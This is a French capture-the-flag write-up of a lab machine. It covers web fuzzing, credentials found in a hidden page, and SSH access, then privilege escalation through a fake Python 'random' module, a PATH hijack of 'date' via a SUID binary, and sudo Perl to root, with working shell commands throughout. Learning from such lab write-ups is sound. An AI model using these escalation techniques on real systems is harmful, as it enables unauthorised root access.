# Rapport — TOSS A COIN

## 1. Initialisation de l'environnement

Nous avons commencé par lancer notre environnement de travail Exegol et configurer le VPN pour accéder au réseau cible :

```bash
exegol start BS --vpn "C:\\dev\\cyber\\EPI_Renaud_Baussart.ovpn"
```

---

## 2. Reconnaissance Web et Fuzzing

Une fois sur le réseau, la première étape a consisté à énumérer les répertoires web disponibles sur la cible avec `ffuf` :

```bash
ffuf -c -w `fzf-wordlists` -u "[http://10.10.0.54/FUZZ](http://10.10.0.54/FUZZ)"
```

Résultat : Découverte des répertoires `/img` et `/t`.

Nous avons complété cette recherche avec `gobuster` pour trouver des fichiers spécifiques :

```bash
gobuster dir -u [http://10.10.0.54/](http://10.10.0.54/) -w /usr/share/seclists/Discovery/Web-Content/common.txt -x txt,php,html,bak -t 3
```

Résultat : Mise en évidence de fichiers de configuration Apache protégés (`.htaccess`, `.htpasswd`).

---

## 3. Exploration des chemins imbriqués (Rabbit Hole)

En creusant le répertoire `/t` découvert précédemment, nous avons relancé un fuzzing :

```bash
ffuf -c -w `fzf-wordlists` -u "[http://10.10.0.33/t/FUZZ](http://10.10.0.33/t/FUZZ)"
```

Cette exploration nous a conduits dans une arborescence très profonde formant une phrase cachée. En suivant le chemin complet, nous avons accédé à la page finale :

```bash
curl [http://10.10.0.20/t/o/s/s/_/a/_/c/o/i/n/_/t/o/_/y/o/u/r/_/w/i/t/c/h/e/r/_/o/h/_/v/a/l/l/e/y/_/o/f/_/p/l/e/n/t/y/](http://10.10.0.20/t/o/s/s/_/a/_/c/o/i/n/_/t/o/_/y/o/u/r/_/w/i/t/c/h/e/r/_/o/h/_/v/a/l/l/e/y/_/o/f/_/p/l/e/n/t/y/)
```

Résultat : Nous avons récupéré des identifiants en clair dans le texte de la page :
```text
jaskier:YouHaveTheMostIncredibleNeckItsLikeASexyGoose
```

---

## 4. Accès Initial via SSH

Avant de nous connecter, nous avons nettoyé notre fichier `known_hosts` pour éviter un conflit d'empreinte lié aux redémarrages de la machine cible :

```bash
ssh-keygen -f "/root/.ssh/known_hosts" -R "10.10.0.20"
```

Nous nous sommes ensuite connectés avec les identifiants trouvés :

```bash
ssh jaskier@10.10.0.3
```
*(Note : l'IP a varié au cours des tests, passant à 10.10.0.3, mais l'authentification a fonctionné).*

Nous avons obtenu un shell sur la machine `the_continent` en tant que `jaskier`.

---

## 5. Énumération Système et Élévation de Privilèges

Une fois connectés, nous avons inspecté le dossier `/home` et identifié plusieurs utilisateurs : `ciri`, `geralt`, `jaskier`, `yen`.

Dans le répertoire personnel de notre utilisateur (`/home/jaskier`), nous avons trouvé deux fichiers intéressants :
* `user.txt` (contenant probablement le premier flag)
* `toss-a-coin.py`

Pour vérifier nos vecteurs d'élévation de privilèges, nous avons listé nos droits `sudo` :

```bash
sudo -l
```

Résultat :
```text
User jaskier may run the following commands on the_continent:
    (yen) /usr/bin/python3 /home/jaskier/toss-a-coin.py
```

Cette règle indique que `jaskier` est autorisé à exécuter le script Python `toss-a-coin.py` en usurpant l'identité de l'utilisateur `yen` sans avoir besoin du mot de passe de cette dernière.

---

## 6. Exploitation via Python Module Hijacking (Vers l'utilisateur yen)

En lisant le contenu du script `/home/jaskier/toss-a-coin.py`, on constate qu'il importe le module natif `random`. 
Puisque ce script est exécuté depuis le répertoire `/home/jaskier` (sur lequel l'utilisateur courant a les droits d'écriture), il est possible de créer un fichier nommé `random.py` localement. Ce faux fichier sera chargé par Python en priorité par rapport au module standard du système.

```bash
cat > /home/jaskier/random.py <<'EOF'
import os
os.system("/bin/bash")
EOF
```

En lançant l'exécution du script avec `sudo -u yen`, notre faux module est chargé et nous obtenons un shell sous l'identité de `yen`.

---

## 7. Exploitation via PATH Hijacking (Vers l'utilisateur geralt)

Une fois connecté sur le compte de `yen`, l'inspection de son répertoire révèle un binaire nommé `portal` qui possède des permissions SUID spéciales. 
L'extraction des chaînes de caractères de cet exécutable (avec la commande `strings`) montre qu'il fait appel à la commande système `date` sans spécifier son chemin absolu (`/usr/bin/date`).

Le système d'exploitation va donc chercher ce programme en parcourant les dossiers listés dans la variable d'environnement `$PATH`.

```bash
mkdir -p /tmp/fakebin
cat > /tmp/fakebin/date <<'EOF'
#!/bin/bash
exec /bin/bash -p
EOF
chmod +x /tmp/fakebin/date

export PATH=/tmp/fakebin:$PATH
```

En exécutant `/home/yen/portal`, Linux trouve notre faux programme `date` en premier et l'exécute, nous octroyant un shell avec les privilèges de l'utilisateur `geralt`.

---

## 8. Élévation finale (Vers root)

Sur le compte de `geralt`, une vérification des permissions sudo révèle une nouvelle règle critique :
* `geralt ALL = (root) NOPASSWD: /usr/bin/perl`

Cette configuration autorise `geralt` à exécuter l'interpréteur Perl en tant que `root`, sans fournir de mot de passe. Le langage Perl permettant nativement d'interagir avec le système, l'élévation finale est très rapide.

```bash
sudo /usr/bin/perl -e 'exec "/bin/bash";'
```

Le shell `root` obtenu permet finalement de lire le fichier `/root/root.txt` et de récupérer le flag.

---

# Chaîne complète d'exploitation

Authentification SSH réussie avec le compte `jaskier`.
 ↓
Exécution d'un script via `sudo` vers le compte `yen`.
 ↓
Détournement de bibliothèque (**Python Module Hijacking**) avec un faux fichier `random.py`.
 ↓
Énumération et exécution du binaire SUID `portal`.
 ↓
Détournement de variable d'environnement (**PATH Hijacking**) via un faux exécutable `date` pour devenir `geralt`.
 ↓
Abus de la permission `sudo NOPASSWD` sur le binaire `/usr/bin/perl` pour devenir superutilisateur.
 ↓
Lecture du flag `root`.

# Faiblesses utilisées

1. **Python Module Hijacking** : L'exécution d'un programme Python disposant de privilèges depuis un répertoire où un attaquant possède des droits d'écriture permet de falsifier des dépendances (les modules importés).
2. **PATH Hijacking** : L'omission des chemins absolus lors d'appels système dans un exécutable SUID permet à un attaquant de forcer le programme à exécuter des binaires malveillants en modifiant la variable d'environnement `$PATH`.
3. **Configuration sudo dangereuse** : Permettre l'exécution sans mot de passe d'un langage de script puissant comme Perl (qui peut nativement faire des appels système) équivaut à donner un accès administrateur direct à l'utilisateur.